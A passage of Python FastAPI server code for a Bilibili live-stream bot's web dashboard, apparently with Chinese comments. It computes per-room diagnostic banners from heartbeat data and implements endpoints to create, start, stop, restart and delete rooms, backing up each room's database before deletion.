            r["account_nick"] = accounts_map.get(str(r["account_uid"]), "")
        rid = r["room_id"]
        # 心跳（进程活着但掉线时前端能显示细节）。先读，因为「凭证到底恢复了没有」
        # 要以心跳里的 waiting_login 为准，不能只看文件时间。
        hb = _read_room_json(rid, "bot_status.json")
        r["heartbeat"] = hb
        hb_age = now - _safe_int(hb.get("ts")) if _safe_int(hb.get("ts")) else None
        r["heartbeat_age"] = hb_age
        # B站凭证状态（needs_login → 前端引导重新扫码）
        auth_st = _read_room_json(rid, "auth_status.json")
        r["auth_status"] = auth_st.get("status", "ok")
        r["auth_reason"] = auth_st.get("reason", "")
        # 用户已经重新扫码（凭证文件比状态文件新）时不必再提示，等机器人自己恢复。
        #
        # **但心跳说还在等登录时不能这么判。** credential.json 会被任何一个
        # 用同一账号的房间「验证成功」时重写（`_save_credential`），mtime 就新了；
        # 如果这个房间的凭证其实仍然失效，界面会把红条收起来 —— 用户看到的是
        # 「打开一切正常」，实际机器人一直在等扫码，礼物一条也统计不上。
        if r["auth_status"] == "needs_login" and r.get("account_uid") and not hb.get("waiting_login"):
            try:
                cred_file = _get_account_dir(str(r["account_uid"])) / "credential.json"
                status_file = _room_data_file(rid, "auth_status.json")
                if cred_file.exists() and status_file.exists():
                    cred_mtime = int(cred_file.stat().st_mtime)
                    status_mtime = int(status_file.stat().st_mtime)
                    if cred_mtime > status_mtime + 5:
                        r["auth_status"] = "ok"
                        r["auth_reason"] = ""
            except Exception:  # noqa: BLE001
                pass
        # 后台任务彻底停摆（必现故障被限流放弃）：进程和心跳都正常，
        # 但某项功能已经不再工作 —— 最典型的是「机器人开着但一句话都不说」。
        dead = hb.get("bg_dead") or []
        if isinstance(dead, list) and dead:
            r["bg_dead"] = [str(x) for x in dead]
        # 「收到礼物但没记上」：分成解码失败 / 缺昵称 / 缺 uid / 去重四类。
        # 以前只有 dropped_no_uid 一项，其他三类都是静默丢弃 —— 用户报
        # 「统计全是 0」时我们完全无法判断是哪一类。
        seen = _safe_int(hb.get("gift_seen") or 0)
        recorded = _safe_int(hb.get("gift_recorded") or 0)
        decode_fail = _safe_int(hb.get("gift_dropped_decode") or 0)
        no_uname = _safe_int(hb.get("gift_dropped_no_uname") or 0)
        no_uid = _safe_int(hb.get("dropped_no_uid") or 0)
        dup = _safe_int(hb.get("gift_dropped_dup") or 0)
        # 「收到但一件都没记上」才算问题。但**全部被去重**是正常的：
        # 灰度期同一件礼物会同时走新旧协议推两次，seen 涨而 recorded 不涨。
        # 只有「丢掉的比重复的多」才说明真的丢了东西。
        really_dropped = (seen - recorded - dup) > 0
        unknown_gift = hb.get("unknown_gift_events") or []
        if not isinstance(unknown_gift, list):
            unknown_gift = []
        # 「收到礼物类事件但我不会处理」是协议变更最直接的证据，单独报出来。
        # 这种情况 gift_seen 可能是 0（根本没进解析），所以不能只看 seen。
        #
        # **但必须看「最近还在出现吗」**：`_unknown_gift_like` 在 Bot 侧从不清空
        # （它是「见过哪些新名字」的诊断集合），只看非空的话，灰度期见过一次
        # 新协议名之后，统计完全正常、红条却挂到进程重启为止。
        # 和 no_uid / decode 失败同一个口径：15 分钟内还出现才算「现在有问题」。
        unknown_age = _safe_int(hb.get("unknown_gift_age_seconds"))
        unknown_recent = bool(unknown_gift) and (unknown_age < 0 or unknown_age < 900)
        if unknown_recent and not r.get("gift_issue"):
            r["gift_issue"] = {
                "seen": seen, "recorded": recorded, "decode_failed": decode_fail,
                "no_uid": no_uid, "no_uname": no_uname, "dup": dup,
                "unknown_events": [str(x) for x in unknown_gift],
            }
        # **只要「最近还在丢」就必须提示。** 这类礼物在 `_handle_gift_payload`
        # 里是**先 return**（uid<=0 无法归属），`gift_seen` 根本没加一 ——
        # 所以以前 `seen > 0 and recorded == 0` 这个条件永远不成立，
        # 界面里「缺用户信息通常是登录态失效」那一支是死代码：用户看到所有统计是 0，
        # 页面上却一条提示都没有。这是「关键词能触发但统计全是 0」最难查的形态。
        #
        # 判定用 `no_uid_age_seconds`（多久没再丢）而不是累计值的非零性：
        #   - 累计值永不清零 → 用户重新登录后红条一直挂着，以为没修好；
        #   - 反过来把累计值清零 → 「已累计 N 条」不真实，也不该篡改诊断数据。
        # 15 分钟内还丢过就提示；更早丢的不再打扰（累计值仍在提示文案里）。
        no_uid_age = hb.get("no_uid_age_seconds")
        try:
            no_uid_age = int(no_uid_age)
        except (TypeError, ValueError):
            no_uid_age = -1
        no_uid_recent = no_uid > 0 and 0 <= no_uid_age < 900
        # 解码失败也要看「最近还在失败吗」：只靠累计值的话，五天前一条 V2
        # 解不开会让红条挂到进程重启为止（同一个累计值陷阱）。
        try:
            decode_age = _safe_int(hb.get("gift_decode_fail_age_seconds"))
        except (TypeError, ValueError):
            decode_age = -1
        decode_recent = decode_fail > 0 and (decode_age < 0 or decode_age < 900)
        if decode_recent or no_uid_recent or (seen > 0 and recorded == 0 and really_dropped):
            r["gift_issue"] = {
                "seen": seen,
                "recorded": recorded,
                "decode_failed": decode_fail,
                "no_uid": no_uid,
                "no_uname": no_uname,
                "dup": dup,
                # 以前这里是硬编码的 `[]`：机器人明明在心跳里写了
                # `unknown_gift_events`（「B站 推出了我不认识的礼物类事件」的直接证据），
                # 只有「仅仅出现未知事件」这一条支路会透出它；一旦同时有解码失败
                # 或缺 uid，列表就被清空 —— 而那正是最需要它的时刻。
                # 只透出**最近还在出现**的名字：历史遗留的名字会误导排查方向。
                "unknown_events": ([str(x) for x in unknown_gift]
                                   if unknown_recent else []),
            }
        # 写统计失败（数据库被锁 / 磁盘满 / 目录只读）：礼物和上舰会**真的丢掉**，
        # 而心跳里一直有这个 `dropped_stats` 计数 —— 只是以前 WebUI 从来不读它。
        # 于是用户看到的现象是「统计比实际少」，页面上一切正常、日志里一句 error。
        # 和 no_uid 一样按「最近还在失败吗」判定，累计值只用于显示。
        dropped_stat = _safe_int(hb.get("dropped_stats") or 0)
        try:
            stat_age = _safe_int(hb.get("stats_fail_age_seconds"))
        except (TypeError, ValueError):
            stat_age = -1
        if dropped_stat > 0 and 0 <= stat_age < 900:
            r["stats_issue"] = {"dropped": dropped_stat, "age": stat_age}
        # 弹幕连接不正常：进程活着、心跳也在写，但**连接断了或半开**。
        # 这三个字段（danmaku_connected / danmaku_task_alive / event_silent_seconds）
        # 一直在心跳里，但 WebUI 从来没读过 —— 于是「机器人开着但一句话不说、
        # 礼物一件不统计」时界面上完全正常，用户只能说「莫名其妙关了」。
        # 阈值和守护进程一致（180 秒没有任何事件 = 半开连接）。
        try:
            silent = _safe_int(hb.get("event_silent_seconds"))
        except (TypeError, ValueError):
            silent = -1
        task_alive = hb.get("danmaku_task_alive")
        connected = hb.get("danmaku_connected")
        # **没开播时本来就没有弹幕连接，那不是故障。**
        # `danmaku_task_alive` 在「主播没开播」时必然为 False —— 以前不判
        # `live` 就直接报 `task_dead`，于是**每一个没在直播的房间**都挂着
        # 「收弹幕的后台任务已经停了，现在不会收到任何弹幕和礼物」的红条。
        # 那是房间最常见的状态（一天里大部分时间），用户会因此学会无视所有横幅 ——
        # 包括真正要紧的「凭证失效」和「写得进库失败」。
        # 现在只在**确实在播**（live=True）时要求连接存在。
        # live 缺失（老版本机器人写的心跳）时保持旧行为，宁可多报不要漏报。
        live_now = hb.get("live")
        # hb_age 上面已经算过（None = 从没有过心跳文件）
        if r.get("status") == "running" and hb_age is not None and hb_age < 120:
            if live_now is not False:
                if task_alive is False:
                    r["conn_issue"] = {"kind": "task_dead", "silent": silent}
                elif silent >= _DANMAKU_SILENCE_HINT:
                    r["conn_issue"] = {"kind": "silent", "silent": silent,
                                       "connected": bool(connected)}
        # 「查不到直播间状态」：和「没开播」在 `_is_room_live()` 里都返回 False，
        # 但后果完全不同 —— 查不到就意味着不知道该不该连弹幕，可能整场都不统计。
        try:
            live_fail_age = _safe_int(hb.get("live_check_fail_age_seconds"))
        except (TypeError, ValueError):
            live_fail_age = -1
        live_fail_count = _safe_int(hb.get("live_check_fail_count") or 0)
        if live_fail_count > 0 and 0 <= live_fail_age < 900:
            r["live_issue"] = {"count": live_fail_count, "age": live_fail_age}
        # ── 事件诊断：回答「统计为什么是 0」而**什么都没丢**的那种情况 ──
        #
        # `gift_issue` 只在「收到了但丢了」时出现。但用户报的「所有统计都是 0」
        # 最常见的是另一种：**一件礼物都没收到**（连接不通 / 根本不在播），
        # 或者**收到了但我们不认识的事件名**（B站 改了协议），
        # 这两种 `gift_seen` 都是 0 → `gift_issue` 永远不成立 → 界面一片正常。
        #
        # 机器人早就在心跳里写了三样东西，WebUI 一个都没读过：
        #   `event_types`    —— 最近收到的事件类型 Top12 及次数
        #   `last_gift_ts`   —— 最后一件礼物是什么时候
        #   `last_danmaku_ts`—— 最后一条弹幕是什么时候
        # 有了它们就能把「没收到」和「收到了但不是礼物」区分开：
        #   event_types 有内容，但没有一个 SEND_GIFT* → 协议名变了（或者礼物走了新通道）
        #   event_types 全空 + last_*_ts = -1       → 这个连接从来没收到过东西
        gift_activity: dict[str, Any] = {}
        et = hb.get("event_types")
        if isinstance(et, dict):
            cleaned = {}
            for k, v in et.items():
                try:
                    cleaned[str(k)] = int(v)
                except (TypeError, ValueError):
                    continue
            if cleaned:
                gift_activity["event_types"] = cleaned
        for src_key, out_key in (("last_gift_ts", "last_gift_age_seconds"),
                                 ("last_danmaku_ts", "last_danmaku_age_seconds")):
            try:
                ts = _safe_int(hb.get(src_key) or 0)
            except Exception:  # noqa: BLE001
                # `int(float('inf'))` 抛 **OverflowError**，不在 (TypeError, ValueError)
                # 里 —— 一条脏心跳就能让整个 `/api/rooms` 500（用户看到「后台打不开」）。
                # 和第 58 轮 `_safe_int` 是同一类错误，这里别再犯。
                ts = 0
            # -1 = 从没收到过（和 no_uid_age_seconds 同一个口径）
            gift_activity[out_key] = (now - ts) if ts > 0 else -1
        # **必须无条件透出**：`verdict == "no_events"`（连事件都没收到）恰恰是
        # 「礼物统计一直是 0」最常见的原因，而它前面那几个字段全是空值 ——
        # 用「有内容才透出」当门禁，等于把最要紧的那种情况挡在门外。
        if hb:
            # 把「判断」放在后端而不是模板里：模板里的 `Object.assign` /
            # 条件写错一次就是整块不渲染，而 python 侧可以直接被自检覆盖。
            ets = gift_activity.get("event_types") or {}
            gift_like = sorted(k for k in ets if _looks_like_gift_event(k))
            gift_activity["gift_event_types"] = gift_like
            gift_age = gift_activity["last_gift_age_seconds"]
            danmaku_age = gift_activity["last_danmaku_age_seconds"]
            # ── 只有「机器人**本来就应该在收数据**」时才对这个下结论 ──
            # 这三条门禁缺一条就是误报，而误报比漏报更伤：用户一旦学会无视横幅，
            # 真正要紧的「凭证失效 / 写不进库」也会被一起无视。
            #   ① 必须真的在播（live=True）。没开播时压根不该连弹幕，
            #      「一件事件都没收到」是正常的 —— 一天里大部分时间都是这个状态。
            #   ② 不能是在等扫码。那时 `auth_status=needs_login`，
            #      界面上已经有「请去扫码」的红条了，再说「连接没打通」是自相矛盾的误导。
            #   ③ 心跳必须新鲜。心跳停了说明机器人不动了，
            #      这时所有计数都是冻结的，另一条横幅已经在说这件事。
            expect_data = (
                live_now is True
                and r.get("status") == "running"
                and r.get("auth_status") != "needs_login"
                and not hb.get("waiting_login")
                and hb_age is not None and hb_age < 120
            )
            if not expect_data:
                gift_activity["verdict"] = ""
            elif not ets and gift_age < 0 and danmaku_age < 0:
                # 在播，但连心跳事件都没收到过：连接层面就没打通
                gift_activity["verdict"] = "no_events"
            elif ets and not gift_like and (gift_age < 0 or gift_age >= 600):
                # 有事件在流（说明连接是通的），但一个礼物类事件都没见过
                gift_activity["verdict"] = "no_gift_events"
            elif gift_age >= 900:
                # 收到过礼物，但已经 15 分钟没新的了
                gift_activity["verdict"] = "gift_stale"
            else:
                gift_activity["verdict"] = ""
            r["gift_activity"] = gift_activity
        # 后台任务被自动重建过：说明有东西反复崩，「偶尔不说话/不回复」的来源。
        # **只在最近重建过时才报**：`bg_restarts` 是累计值，以前一直挂着黄条 ——
        # 「五天前崩过一次」和「现在每 30 秒崩一次」在界面上长得一模一样，
        # 结果就是用户学会无视所有横幅。累计次数仍然显示，但只作参考。
        try:
            restarts = _safe_int(hb.get("bg_restarts") or 0)
        except (TypeError, ValueError):
            restarts = 0
        try:
            restart_age = _safe_int(hb.get("bg_restart_age_seconds"))
        except (TypeError, ValueError):
            restart_age = -1
        if restarts > 0 and (restart_age < 0 or restart_age < 900):
            r["bg_restarts"] = restarts
        # 「明细 vs 月度汇总」偏差：机器人启动时算一次，写进心跳。
        # 用户看到的所有月度数字都来自汇总表，而汇总可能早就漏写了一大截
        # （真实库实测少了 100 个事件 / 599 件礼物），界面上却毫无痕迹。
        drift = hb.get("stats_drift")
        if isinstance(drift, dict) and drift.get("ok") is False:
            r["stats_drift"] = drift
        # 上次崩溃记录
        crash = _read_crash_info(rid)
        if crash:
            r["crash_info"] = crash
            # 暂停自动重启时要一直显示（不然用户过十几分钟回来提示就消失了，
            # 又变成「莫名其妙停了」）；普通崩溃只在 15 分钟内提示「已自动重启」。
            r["recent_crash"] = bool(crash.get("paused")) or (now - _safe_int(crash.get("ts") or 0)) < 900
        else:
            r["recent_crash"] = False
        # 「进程说是 running，但心跳已经停了」—— 用户最容易误解的状态：
        # 页面🟢运行中，实际机器人已经卡死/被系统挂起/内嵌 Task 死在事件循环外。
        # 心跳每 15 秒写一次，超过 `_HEARTBEAT_STALE` 没有任何更新就基本可以确定它不动了。
        if (r.get("status") == "running" and hb_age is not None
                and hb_age > _HEARTBEAT_STALE):
            r["stale_heartbeat"] = hb_age
        # 心跳**自己写失败过**：这时候界面看到的所有心跳字段都是冻结的旧值，
        # 用户会以为「机器人卡死了」，而真正原因是文件被占用（Windows 上
        # WebUI 正在读 bot_status.json 时 `os.replace` 会失败）。
        # 机器人在恢复写成功后才报得出来，所以这条只在「刚才失败过」时显示。
        try:
            hb_fail_streak = _safe_int(hb.get("heartbeat_write_fail_streak") or 0)
        except Exception:  # noqa: BLE001
            hb_fail_streak = 0
        try:
            hb_fail_age = _safe_int(hb.get("heartbeat_write_fail_age_seconds"))
        except Exception:  # noqa: BLE001
            hb_fail_age = -1
        if hb_fail_streak > 0 and 0 <= hb_fail_age < 900:
            r["heartbeat_write_issue"] = {"streak": hb_fail_streak, "age": hb_fail_age}
        # ── 配置与运行中的机器人不同步 ────────────────────────────────
        # WebUI 每次请求都重新读 config.yaml，而机器人用的是**启动时的快照**。
        # 用户改了 `storage.sqlite_path` / `account_uid` / `room_display_id`
        # 之后不重启，两边就各看各的：
        #   - 库路径变了 → 界面立刻改读新文件（不存在）→ 统计全 0，
        #     而机器人还在写旧库、一切正常。实测确认过这条。
        #   - 账号变了 → 机器人还在用旧账号发弹幕，界面显示的是新账号。
        #   - 直播号变了 → 机器人连的是旧直播间。
        # 这三种都不报错、不写日志，用户只能看到「统计是 0 / 设置没生效」。
        if r.get("status") == "running" and hb_age is not None and hb_age < 120:
            drift: list[str] = []
            hb_db = str(hb.get("db_path") or "")
            if hb_db:
                try:
                    now_db = norm_path(_room_db_path(rid))
                except Exception:  # noqa: BLE001
                    now_db = ""
                if now_db and norm_path(hb_db) != now_db:
                    drift.append("db_path")
            hb_acc = str(hb.get("account_uid") or "")
            cfg_acc = str(r.get("account_uid") or "")
            # 空串不算漂移：老心跳没有这个字段，或者本来就没绑账号
            if hb_acc and cfg_acc and hb_acc != cfg_acc:
                drift.append("account_uid")
            try:
                hb_room = _safe_int(hb.get("room_display_id") or 0)
                cfg_room = _safe_int(r.get("room_display_id") or 0)
            except Exception:  # noqa: BLE001
                hb_room = cfg_room = 0
            if hb_room and cfg_room and hb_room != cfg_room:
                drift.append("room_display_id")
            if drift:
                r["config_drift"] = {"fields": drift}
        # 配置读不出来 → 必须挂在卡片上，不能只是一张「名字空、停着」的房间。
        # 用户看到空白卡片只会说「机器人又不工作了」，而真正原因（YAML 语法错 /
        # 顶层不是键值对 / 空文件）就摆在 `rooms/<id>/config.yaml` 里。
        if r.get("config_error"):
            r["status_note"] = f"配置读不出来（{r['config_error']}）"
        elif r.get("status") == "running" and r["auth_status"] == "needs_login":
            r["status_note"] = "运行中（等待重新登录）"
        # **没在跑 + 凭证失效**：这是「打开软件时凭证已经过期」最常见的样子。
        # 以前这个组合 `status_note` 保持 None，卡片上只写「已停止」——
        # 用户看到的是「机器人没起来」，而真正原因（要去扫码）藏在另一个字段里，
        # 只有点开详情才会看见。现在直接写在卡片上。
        elif r["auth_status"] == "needs_login":
            r["status_note"] = "未启动：需要重新登录 B站账号（用户管理 → B站账号）"
        elif r["auth_status"] == "error":
            r["status_note"] = "已停止：上次运行异常退出，详情见该房间日志"
        elif r.get("status") == "running" and r.get("stale_heartbeat"):
            r["status_note"] = f"运行中但已 {r['stale_heartbeat']} 秒没有心跳（可能已经卡死）"
        # **「统计全是 0」必须在卡片上就能看见**，不能只有点进详情才看到红条。
        # 用户的原话就是「关键词能触发，但所有统计都是 0」—— 卡片上写着「运行中」，
        # 他只会觉得统计功能坏了。gift_issue 是「收到了但没记上」，
        # stats_issue 是「写库失败真的丢了」，两者都在心跳里有确凿证据。
        elif r.get("status") == "running" and r.get("gift_issue"):
            r["status_note"] = "运行中（收到的礼物没能记上，详见房间详情）"
        elif r.get("status") == "running" and r.get("stats_issue"):
            r["status_note"] = "运行中（写统计失败，可能有礼物没记上）"
        elif r.get("status") == "running" and r.get("config_drift"):
            r["status_note"] = "运行中（配置已改，需要重启）"
        elif r.get("status") == "running" and r.get("heartbeat_write_issue"):
            r["status_note"] = "运行中（心跳写入曾失败）"
        elif r.get("status") == "running" and r.get("live_issue"):
            r["status_note"] = "运行中（查不到直播间状态）"
        elif r.get("status") == "running" and r.get("conn_issue"):
            r["status_note"] = "运行中（弹幕连接不正常）"
        elif r.get("status") == "running" and r.get("bg_dead"):
            r["status_note"] = "运行中（部分功能已停摆）"
        elif r.get("stats_drift"):
            # 放在最后：凭证失效 / 连着坏 / 写不进库都比这个紧急。
            d = r["stats_drift"]
            miss = _safe_int(d.get("gift_missing_items") or 0)
            miss_v = _safe_int(d.get("gift_missing_value") or 0)
            if miss != 0:
                word = f"少了 {miss} 件" if miss > 0 else f"多记了 {-miss} 件"
            elif miss_v != 0:
                # 件数对得上、只有金额不一样（真实库里就有这种）。
                # 说「少了 0 件」等于没说。
                word = (f"金额少了 {miss_v} 电池" if miss_v > 0
                        else f"金额多记了 {-miss_v} 电池")
            else:
                word = ""
            r["status_note"] = (f"统计汇总与明细不一致（{word}，详见房间详情 → 统计自检）"
                                if word else
                                "统计汇总与明细不一致（详见房间详情 → 统计自检）")
    return rooms


@app.get("/api/rooms")
async def api_list_rooms(request: Request):
    """列出所有房间及状态."""
    # 逐房间读配置/心跳/凭证状态是同步 IO + YAML 解析，房间一多就把事件循环卡住
    # （30 个房间实测 351ms）。整段丢线程，循环上只留便宜的权限过滤。
    rooms = await asyncio.to_thread(_rooms_list_blocking)
    # 根据用户角色过滤
    token = request.cookies.get("session", "")
    _, role, allowed = _user_role(token)
    if role != "admin":
        # 非管理员一律按 allowed_rooms 过滤。
        # 以前是 `if role in ("user", "streamer") and allowed:` —— allowed 为空时
        # **不过滤**，于是「一个房间都没分配」的账号反而能看到所有房间。
        rooms = [r for r in rooms if r["room_id"] in (allowed or [])]
    return {"rooms": rooms}


@app.post("/api/rooms")
async def api_create_room(request: Request):
    """新建房间: 传入 anchor_uid, 可选 room_display_id / bot_name / port."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    anchor_uid = body.get("anchor_uid")
    if not anchor_uid:
        return JSONResponse({"error": "请填写主播 UID"}, status_code=400)

    # 检查直播间号
    room_display_id = body.get("room_display_id")
    if not room_display_id:
        return JSONResponse({"error": "请填写直播间号（room_display_id）"}, status_code=400)

    room_id = str(room_display_id).strip()
    # 这里同样是拼路径（rooms/<room_id>/），必须校验形状
    if not _valid_ident(room_id):
        return JSONResponse({"error": "直播间号只能是数字/字母（1-32 位）"}, status_code=400)
    from app.config import ensure_room_dirs, get_room_path
    room_dir = ensure_room_dirs(room_id, base_dir=_ROOMS_BASE_DIR)
    cfg_path = room_dir / "config.yaml"

    if cfg_path.exists():
        return JSONResponse({"error": f"房间 {room_id} 已存在"}, status_code=409)

    # 从模板复制一份配置：优先 config.example.yaml，其次任意可用的 config.yaml；
    # 都找不到时按内置默认值生成（绝不让「新建房间」卡在这里）
    import shutil
    from app.config import find_template_config, write_default_config

    src = find_template_config(_ROOMS_BASE_DIR)
    if src:
        shutil.copy2(str(src), str(cfg_path))
        logger.info("新建房间 %s：配置模板取自 %s", room_id, src)
    else:
        write_default_config(cfg_path)
        logger.warning("新建房间 %s：未找到任何配置模板，已按内置默认值生成", room_id)

    # 写入房间配置
    port = body.get("port", 8000)
    room_name = body.get("room_name", "")
    if not room_name:
        # 尝试从 B站 API 获取主播用户名
        try:
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Referer": "https://www.bilibili.com/",
            }
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8), headers=headers) as s:
                async with s.get(f"https://api.bilibili.com/x/web-interface/card?mid={anchor_uid}") as r:
                    if r.status == 200:
                        j = await r.json()
                        if j.get("code") == 0:
                            room_name = j.get("data", {}).get("card", {}).get("name", "")
        except Exception:
            pass
        if not room_name:
            room_name = str(anchor_uid)
    bot_name = f"ayabot{room_id[:4]}"
    from app.config import update_config_from_dict
    cfg_update = {
        "room_display_id": int(room_display_id),
        "anchor_uid": int(anchor_uid),
        "bot_name": bot_name,
        "room_name": room_name,
        "web_ui": {"port": int(port)},
    }
    try:
        update_config_from_dict(cfg_update, str(cfg_path))
    except ConfigError as exc:
        # 模板文件本身就是坏的：把话说清楚，别让用户对着一句 500 猜
        logger.warning("room created but template write failed: %s", exc)
        return JSONResponse({"ok": False, "error": str(exc), "config_error": True},
                            status_code=422)

    logger.info("room created: id=%s uid=%s port=%s", room_id, anchor_uid, port)
    return {"ok": True, "room_id": room_id, "room_display_id": room_display_id}


@app.post("/api/rooms/{room_id}/start")
async def api_start_room(room_id: str):
    """启动房间 Bot（自动选择同进程/子进程模式）。"""
    if not _room_exists(room_id):
        return JSONResponse({"error": f"房间 {room_id} 不存在"}, status_code=404)
    ok = await start_room_async(room_id)
    if not ok:
        # 把「为什么起不来」直接告诉用户。最常见的是配置写错（ConfigError），
        # 那种情况下日志里有一行人能看懂的话，但用户不该被迫去翻日志。
        detail = str(_read_room_json(room_id, "bot_error.json").get("reason") or "")
        msg = f"启动失败：{detail}" if detail else "启动失败，请查看该房间的日志"
        return JSONResponse({"error": msg[:400]}, status_code=500)
    _mark_ok = _mark_desired(room_id, True)
    _save_room_states()
    _clear_crash_state(room_id)
    # **「进程还活着」不等于「启动成功」**。负载高时子进程 8 秒都进不到
    # `load_config()`，配置写错的房间会被报成「已启动」，几秒后自己变回停止，
    # 卡片上还没有原因（用户看到的是「点了启动，闪一下又停了」）。
    # 没看到 `config_ok` 阶段标记就如实说「启动中」，后台观察者会继续确认。
    from app.process_manager import start_verified  # noqa: PLC0415

    if not start_verified(room_id):
        return {"ok": True, "status": "starting",
                "note": "正在启动，尚未确认（配置有问题会在几秒内显示在房间卡片上）",
                "persist_warning": _persist_warning(room_id, _mark_ok, "启动")}
    return {"ok": True, "status": "running",
            "persist_warning": _persist_warning(room_id, _mark_ok, "启动")}


@app.post("/api/rooms/{room_id}/stop")
async def api_stop_room(room_id: str):
    """停止房间 Bot（同时清理同进程和子进程）。"""
    # **先把「期望状态」写成 false，再去停进程**。
    # 反过来的话：`stop_room_async` 一旦抛异常 → desired 仍留在 true →
    # 20 秒后 `_supervise_loop` 看到「期望运行但没在跑」→ 当成崩溃自动重启 →
    # 用户看到的就是「点了停止，过一会儿又开始发弹幕了」。
    mark_ok = _mark_desired(room_id, False)
    await stop_room_async(room_id)
    _save_room_states()
    warn = _persist_warning(room_id, mark_ok, "停止", stopping=True)
    if warn:
        logger.warning("room %s 停止后期望状态没能落盘：%s", room_id, warn)
    return {"ok": True, "status": "stopped", "persist_warning": warn}


@app.post("/api/rooms/{room_id}/restart")
async def api_restart_room(room_id: str):
    """重启房间 Bot（自动选择同进程/子进程模式）。"""
    if not _room_exists(room_id):
        return JSONResponse({"error": f"房间 {room_id} 不存在"}, status_code=404)
    ok = await restart_room_async(room_id)
    if not ok:
        # 200 + {"ok": false} 是同一个病根：前端 `if (res.ok)` 会当成成功，
        # 用户看到「已重启」而机器人根本没起来（第 23 轮在配置保存上修过一次）。
        detail = str(_read_room_json(room_id, "bot_error.json").get("reason") or "")
        msg = f"重启失败：{detail}" if detail else "重启失败，请查看该房间的日志"
        return JSONResponse({"error": msg[:400]}, status_code=500)
    _mark_ok = _mark_desired(room_id, True)
    # 手动重启等于用户明确要求「重新来一次」：清掉崩溃记录和限流计数，
    # 否则「连续 5 次崩溃」的计数留着，下一次崩溃会立刻又被暂停自动重启，
    # 用户会觉得「点了重启也没用」。
    _clear_crash_state(room_id)
    _save_room_states()
    return {"ok": True, "status": "running",
            "persist_warning": _persist_warning(room_id, _mark_ok, "重启")}


_DELETED_ROOMS_DIR = "data/deleted_rooms"
#: 最多保留几个「已删除房间」的备份目录（超出按时间淘汰最旧的）。
_DELETED_ROOMS_KEEP = 10
#: 单库超过这个大小就不复制（复制一次要几十秒，而且磁盘要两倍空间），
#: 但仍然如实告诉用户「没备份」，不制造「可以反悔」的错觉。
_DELETED_ROOM_MAX_BYTES = 300 * 1024 * 1024


def _backup_before_room_delete(room_id: str) -> tuple[str, str]:
    """删房间前把数据库+配置存到 `data/deleted_rooms/<room>_<时间>/`。

    删房间是**最彻底**的破坏性操作：`rmtree` 之后 `bot.db` 里几年的礼物、
    弹幕、上舰记录全都没了。而 `delete_old` / `imports` 撤销 / `stats_repair`
    都做了备份，唯独这里没有 —— 一次误点（前端虽然有一个 `confirm`，
    但它和「删除一条记录」用的是同一个文案级别）就永久丢数据。

    返回 (备份目录, 说明)。说明为空串表示备份成功；否则是「为什么没备份」，
    会原样显示给用户。
    """
    from app.config import get_room_path

    db_path = _room_db_path(room_id)
    if not db_path.exists() or db_path.stat().st_size == 0:
        return "", ""
    size = db_path.stat().st_size
    if size > _DELETED_ROOM_MAX_BYTES:
        return "", (f"数据库 {size // 1048576} MB 超过备份上限"
                    f"{_DELETED_ROOM_MAX_BYTES // 1048576} MB，未备份")

    stamp = time.strftime("%Y%m%d_%H%M%S")
    dest_dir = _base() / _DELETED_ROOMS_DIR / f"{room_id}_{stamp}"
    try:
        dest_dir.mkdir(parents=True, exist_ok=True)
        # 用 SQLite 的 backup()（一致性快照）而不是 copy2：Bot 刚停，
        # 但 -wal 里可能还有未 checkpoint 的页，直接拷主文件会漏数据。
        src = sqlite3.connect(str(db_path))
        try:
            dst = sqlite3.connect(str(dest_dir / "bot.db"))
            try:
                src.backup(dst)
            finally:
                dst.close()
        finally:
            src.close()
        # 配置也留一份：用户重建房间时能照着填。
        # 用 atomic_write_text 而不是裸 write_text —— server.py 的
        # 「唯一一处裸写是清空日志」这条不变量由 check_ident_traversal 守着，
        # 而且备份写到一半崩掉留下半截文件同样会让用户误以为备份可用。
        from app.config import atomic_write_text  # noqa: PLC0415
        cfg = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "config.yaml"
        if cfg.exists():
            atomic_write_text(dest_dir / "config.yaml", cfg.read_text(encoding="utf-8"))
        atomic_write_text(
            dest_dir / "info.txt",
            f"room_id: {room_id}\ndeleted_at: {stamp}\nsize: {size} bytes\n")
    except Exception as exc:  # noqa: BLE001
        logger.warning("room %s 删除前备份失败：%s", room_id, exc)
        return "", f"备份失败：{exc}"

    # 只保留最近 N 份，别让「删房间」把磁盘塞满。
    # **必须按时间排序，不能按目录名**：目录名是 `<room_id>_<时间>`，按名字排序
    # 等于先按房间号排 —— 新建 1900002004_... 会排在旧的 99xxxxxx_... 前面，
    # 于是「刚存好的备份」反而被当成最旧的删掉（实测：备份刚写完就没了）。
    try:
        base = _base() / _DELETED_ROOMS_DIR
        dirs = [d for d in base.iterdir() if d.is_dir()]
        dirs.sort(key=lambda d: d.stat().st_mtime)
        for d in dirs[:-_DELETED_ROOMS_KEEP]:
            shutil.rmtree(str(d), ignore_errors=True)
    except Exception as exc:  # noqa: BLE001
        logger.debug("prune deleted_rooms failed: %s", exc)

    return str(dest_dir), ""


@app.delete("/api/rooms/{room_id}")
async def api_delete_room(room_id: str):
    """删除房间（停止进程 + 备份数据库 + 删目录）."""
    from app.config import get_room_path

    # **必须先停同进程 Bot**：冻结 exe 的房间 Bot 就是当前进程里的 Task，
    # 它开着 bot.db。只删记账再 rmtree，Windows 会抛
    # PermissionError [WinError 32]（文件被占用）→ 接口 500、目录删一半。
    await clean_room_async(room_id)
    _save_room_states()

    # 删除目录（再校验一次：这是唯一一处会 rmtree 用户数据的代码）
    rooms_root = _base() / DEFAULT_ROOMS_DIR
    room_dir = _safe_subdir(rooms_root, str(room_id))
    if room_dir is None:
        return JSONResponse({"error": "房间号不合法"}, status_code=400)

    backup_path, backup_note = ("", "")
    if room_dir.exists():
        backup_path, backup_note = await asyncio.to_thread(
            _backup_before_room_delete, room_id)

    if room_dir.exists():
        # rmtree 放线程里：房间目录里有 bot.db（可能几百 MB）+ 日志，
        # 在事件循环里删会把**所有房间**的机器人一起卡住（exe 模式共用循环）。
        def _rmtree_with_retry() -> Exception | None:
            last: Exception | None = None
            for attempt in range(6):
                try:
                    shutil.rmtree(str(room_dir))
                    return None
                except PermissionError as exc:
                    # 停完 Bot 之后仍可能有「刚写过日志的线程」短暂占着句柄（Windows）
                    last = exc
                    time.sleep(0.2 * (attempt + 1))
                except FileNotFoundError:
                    return None
            return last

